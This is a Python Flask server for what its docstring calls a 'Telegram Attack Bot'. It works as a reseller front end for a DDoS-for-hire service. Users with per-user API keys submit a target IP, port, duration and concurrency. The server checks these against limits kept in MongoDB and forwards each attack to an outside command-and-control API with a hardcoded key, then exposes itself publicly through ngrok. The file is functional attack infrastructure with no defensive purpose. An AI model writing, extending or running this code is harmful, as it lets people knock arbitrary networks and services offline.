#!/usr/bin/env python3
"""
Dummy API Server - Telegram Attack Bot
Runs alongside your bot and forwards attacks to main API
Now with MongoDB Key Management - Each user gets their own API key with custom limits
"""

import json
import logging
import requests
import uuid
import threading
import socket
import os
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
from dotenv import load_dotenv

# Load environment variables
load_dotenv()

# ==================== IMPORTS ====================
from key_manager_mongo import KeyManager

# ==================== CONFIGURATION ====================
# Your REAL API (where attacks actually go)
REAL_API_URL = "https://app.teamc2.xyz/api/attack"
REAL_API_KEY = "I5C624"  # Your real API key

# API Server Configuration
API_PORT = 5000  # Change if 5000 is busy

# Default limits (if key doesn't specify)
DEFAULT_MAX_DURATION = 240
DEFAULT_MIN_DURATION = 30
DEFAULT_MAX_CONCURRENT = 1
DEFAULT_MAX_ATTACKS_PER_HOUR = 300

# Logging
logging.basicConfig(
    format='%(asctime)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Flask app
app = Flask(__name__)
CORS(app)

# In-memory rate limiting (per IP, additional to key limits)
attack_logs = {}

# Store ngrok URL
NGROK_URL = None

# Initialize Key Manager (MongoDB)
key_manager = KeyManager()

# ==================== HELPER FUNCTIONS ====================

def get_local_ip():
    """Get local IP address of the server"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def get_public_ip():
    """Get public IP address"""
    try:
        response = requests.get('https://api.ipify.org?format=json', timeout=5)
        return response.json()['ip']
    except:
        return "Unable to fetch (check internet)"

def detect_ngrok_url():
    """Detect ngrok URL from local ngrok API"""
    global NGROK_URL
    try:
        response = requests.get('http://localhost:4040/api/tunnels', timeout=2)
        if response.status_code == 200:
            data = response.json()
            for tunnel in data.get('tunnels', []):
                if tunnel.get('proto') == 'https':
                    NGROK_URL = tunnel.get('public_url')
                    return NGROK_URL
    except:
        pass
    return None

def check_ip_rate_limit(ip: str, max_per_hour: int = 100) -> bool:
    """Check if IP has exceeded rate limit (additional layer)"""
    now = datetime.now()
    if ip not in attack_logs:
        attack_logs[ip] = []
    
    attack_logs[ip] = [ts for ts in attack_logs[ip] 
                       if (now - ts).total_seconds() < 3600]
    
    if len(attack_logs[ip]) >= max_per_hour:
        return False
    
    attack_logs[ip].append(now)
    return True

def validate_attack_params(target: str, port: int, time: int, concurrent: int, 
                           min_duration: int, max_duration: int, max_concurrent: int) -> tuple:
    """Validate attack parameters based on key limits"""
    errors = []
    
    # Basic IP validation
    parts = target.split('.')
    if len(parts) != 4:
        errors.append("Invalid IP address format")
    else:
        for part in parts:
            if not part.isdigit() or not 0 <= int(part) <= 255:
                errors.append("Invalid IP address range")
                break
    
    # Validate port
    if not 1 <= port <= 65535:
        errors.append("Port must be between 1 and 65535")
    
    # Blocked ports (same as your bot)
    blocked_ports = {443, 8080, 8700, 9031, 17500, 20000, 20001, 20002}
    if port in blocked_ports:
        errors.append(f"Port {port} is blocked")
    
    # Validate duration based on key limits
    if time < min_duration:
        errors.append(f"Duration must be at least {min_duration} seconds (your key limit)")
    if time > max_duration:
        errors.append(f"Duration cannot exceed {max_duration} seconds (your key limit)")
    
    # Validate concurrent based on key limits
    if not 1 <= concurrent <= max_concurrent:
        errors.append(f"Concurrent must be between 1 and {max_concurrent} (your key limit)")
    
    return (len(errors) == 0, errors)

# ==================== API ENDPOINTS ====================

@app.route('/', methods=['GET'])
def home():
    """Health check endpoint"""
    return jsonify({
        "status": "ok",
        "message": "Dummy API Server is running with Key Management",
        "version": "2.0.0",
        "timestamp": datetime.now().isoformat(),
        "ngrok_url": NGROK_URL or "Not detected (run ngrok first)"
    })

@app.route('/api/attack', methods=['GET', 'POST'])
def handle_attack():
    """Main attack endpoint with Key Manager integration"""
    # Get API key from query params or headers
    if request.method == 'GET':
        api_key = request.args.get('api_key')
        target = request.args.get('target')
        port = request.args.get('port')
        time = request.args.get('time')
        concurrent = request.args.get('concurrent', 1)
    else:
        data = request.get_json() or {}
        api_key = data.get('api_key') or request.headers.get('X-API-Key')
        target = data.get('target')
        port = data.get('port')
        time = data.get('time')
        concurrent = data.get('concurrent', 1)
    
    # Log incoming request
    logger.info(f"📥 Received attack request: target={target}, port={port}, time={time}")
    
    # ==================== AUTHENTICATE WITH KEY MANAGER ====================
    is_valid, result = key_manager.validate_key(api_key)
    
    if not is_valid:
        logger.warning(f"❌ Invalid API key attempt: {api_key} - {result}")
        return jsonify({
            "success": False,
            "error": result
        }), 403
    
    # Get key data for limits
    key_data = result
    logger.info(f"✅ Valid API key: Owner={key_data.get('owner')}, Limits: {key_data.get('max_concurrent')}c, {key_data.get('max_attacks_per_hour')}/hr")
    
    # ==================== VALIDATE PARAMETERS ====================
    if not all([target, port, time]):
        return jsonify({
            "success": False,
            "error": "Missing required parameters: target, port, time"
        }), 400
    
    try:
        port = int(port)
        time = int(time)
        concurrent = int(concurrent)
    except ValueError:
        return jsonify({
            "success": False,
            "error": "Invalid parameter types"
        }), 400
    
    # Get limits from key data
    max_concurrent = key_data.get('max_concurrent', DEFAULT_MAX_CONCURRENT)
    max_duration = key_data.get('max_duration', DEFAULT_MAX_DURATION)
    min_duration = key_data.get('min_duration', DEFAULT_MIN_DURATION)
    max_attacks_per_hour = key_data.get('max_attacks_per_hour', DEFAULT_MAX_ATTACKS_PER_HOUR)
    
    # Validate attack parameters with key limits
    is_valid, errors = validate_attack_params(
        target, port, time, concurrent,
        min_duration, max_duration, max_concurrent
    )
    
    if not is_valid:
        return jsonify({
            "success": False,
            "error": " | ".join(errors)
        }), 400
    
    # ==================== IP RATE LIMITING (Additional layer) ====================
    client_ip = request.remote_addr
    if not check_ip_rate_limit(client_ip, max_attacks_per_hour):
        return jsonify({
            "success": False,
            "error": f"Rate limit exceeded. Max {max_attacks_per_hour} attacks/hour for your key."
        }), 429
    
    # ==================== FORWARD TO REAL API ====================
    logger.info(f"🔄 Forwarding attack: {target}:{port} for {time}s from {client_ip}")
    
    try:
        real_params = {
            "api_key": REAL_API_KEY,
            "target": target,
            "port": port,
            "time": time,
            "concurrent": concurrent
        }
        
        logger.info(f"📡 Calling REAL API: {REAL_API_URL}")
        
        response = requests.get(
            REAL_API_URL,
            params=real_params,
            timeout=30,
            headers={
                'User-Agent': 'Dummy-API-Server/2.0',
                'Accept': 'application/json',
                'X-API-Key': REAL_API_KEY
            }
        )
        
        attack_id = str(uuid.uuid4())[:8]
        
        logger.info(f"✅ REAL API Response: {response.status_code}")
        
        if response.status_code == 200:
            return jsonify({
                "success": True,
                "message": "✅ Attack launched successfully!",
                "attack_id": attack_id,
                "target": target,
                "port": port,
                "duration": time,
                "concurrent": concurrent,
                "key_owner": key_data.get('owner'),
                "remaining_rate": max_attacks_per_hour - len(attack_logs.get(client_ip, []))
            })
        else:
            return jsonify({
                "success": False,
                "error": f"Main API error: HTTP {response.status_code}",
                "details": response.text[:200] if response.text else "No details"
            }), response.status_code
            
    except requests.exceptions.ConnectionError:
        logger.error(f"❌ Cannot connect to REAL API: {REAL_API_URL}")
        return jsonify({
            "success": False,
            "error": "Cannot connect to main attack server. Please check if main API is running."
        }), 503
    except requests.exceptions.Timeout:
        logger.error(f"❌ REAL API timeout")
        return jsonify({
            "success": False,
            "error": "Main API timeout. Server might be busy."
        }), 504
    except Exception as e:
        logger.error(f"❌ Forwarding error: {e}")
        return jsonify({
            "success": False,
            "error": f"Internal error: {str(e)[:100]}"
        }), 500

@app.route('/api/health', methods=['GET'])
def health():
    """Health check endpoint"""
    return jsonify({
        "status": "healthy",
        "timestamp": datetime.now().isoformat(),
        "real_api": REAL_API_URL,
        "ngrok_url": NGROK_URL or "Not detected",
        "key_manager": "active",
        "total_keys": key_manager.get_stats().get('total_keys', 0)
    })

@app.route('/api/stats', methods=['GET'])
def stats():
    """Get API statistics"""
    total_attacks = sum(len(logs) for logs in attack_logs.values())
    unique_ips = len(attack_logs)
    key_stats = key_manager.get_stats()
    
    return jsonify({
        "success": True,
        "stats": {
            "total_attacks_last_hour": total_attacks,
            "unique_ips": unique_ips,
            "rate_limit_per_ip": 100,
            "status": "active",
            "key_stats": key_stats
        }
    })

@app.route('/api/keyinfo', methods=['GET'])
def get_key_info():
    """Get information about a specific API key"""
    api_key = request.args.get('api_key')
    
    if not api_key:
        return jsonify({
            "success": False,
            "error": "Missing api_key parameter"
        }), 400
    
    info = key_manager.get_key_info(api_key)
    
    if info:
        # Remove sensitive info
        info.pop('_id', None)
        return jsonify({
            "success": True,
            "info": info
        })
    else:
        return jsonify({
            "success": False,
            "error": "Invalid API key"
        }), 404

def run_flask_app():
    """Run Flask app in separate thread"""
    app.run(host='0.0.0.0', port=API_PORT, debug=False, use_reloader=False, threaded=True)

def start_dummy_api():
    """Start the dummy API server in background thread"""
    global NGROK_URL
    
    # Show server info
    local_ip = get_local_ip()
    public_ip = get_public_ip()
    
    # Try to detect ngrok URL
    print("\n🔍 Checking for ngrok tunnel...")
    for i in range(5):
        ngrok_url = detect_ngrok_url()
        if ngrok_url:
            NGROK_URL = ngrok_url
            break
        import time
        time.sleep(1)
    
    print("\n" + "="*60)
    print("🎯 DUMMY API SERVER - STARTING (Key Manager Integrated)")
    print("="*60)
    print(f"📡 Local Access: http://localhost:{API_PORT}")
    print(f"🏠 Local Network: http://{local_ip}:{API_PORT}")
    
    if NGROK_URL:
        print(f"🌍 NGROK PUBLIC URL: {NGROK_URL}")
    else:
        print(f"🌍 Public Access: http://{public_ip}:{API_PORT} (if port open)")
    
    print(f"🔑 Key Manager: MongoDB Connected")
    print(f"🎯 Forwards to: {REAL_API_URL}")
    print("="*60)
    
    # Get key stats
    stats = key_manager.get_stats()
    print(f"\n📊 Key Manager Statistics:")
    print(f"   Total Keys: {stats['total_keys']}")
    print(f"   Active Keys: {stats['active_keys']}")
    print(f"   Total Attacks: {stats['total_attacks']}")
    
    # Save to file for easy access
    with open("dummy_api_info.txt", "w") as f:
        f.write("DUMMY API SERVER INFO (Key Manager Integrated)\n")
        f.write("="*50 + "\n")
        f.write(f"Local Access: http://localhost:{API_PORT}\n")
        f.write(f"Local Network: http://{local_ip}:{API_PORT}\n")
        
        if NGROK_URL:
            f.write(f"\n⭐ USE THIS NGROK URL:\n")
            f.write(f"API_URL={NGROK_URL}\n")
        else:
            f.write(f"Public Access: http://{public_ip}:{API_PORT}\n")
        
        f.write("\n" + "="*50 + "\n")
        f.write("USERS NEED THEIR OWN API KEYS FROM /apikey COMMAND\n")
        f.write("Example API_KEY format: KEY_a1b2c3d4_e5f6g7h8\n")
    
    print(f"\n✅ Info saved to: dummy_api_info.txt")
    
    if NGROK_URL:
        print(f"\n⭐ NGROK URL: {NGROK_URL}")
        print(f"\n📝 USERS NEED THEIR OWN API KEYS!")
        print(f"   Generate using: /apikey <owner> [limits]")
        print(f"   Or CLI: python3 keygen.py gen <owner>")
    
    print("\n🚀 Starting Flask server...")
    
    # Start Flask server
    api_thread = threading.Thread(target=run_flask_app, daemon=True)
    api_thread.start()
    
    return api_thread

# ==================== IF RUN DIRECTLY ====================
if __name__ == "__main__":
    # For standalone testing
    start_dummy_api()
    
    # Keep main thread alive
    try:
        while True:
            import time
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Dummy API stopped")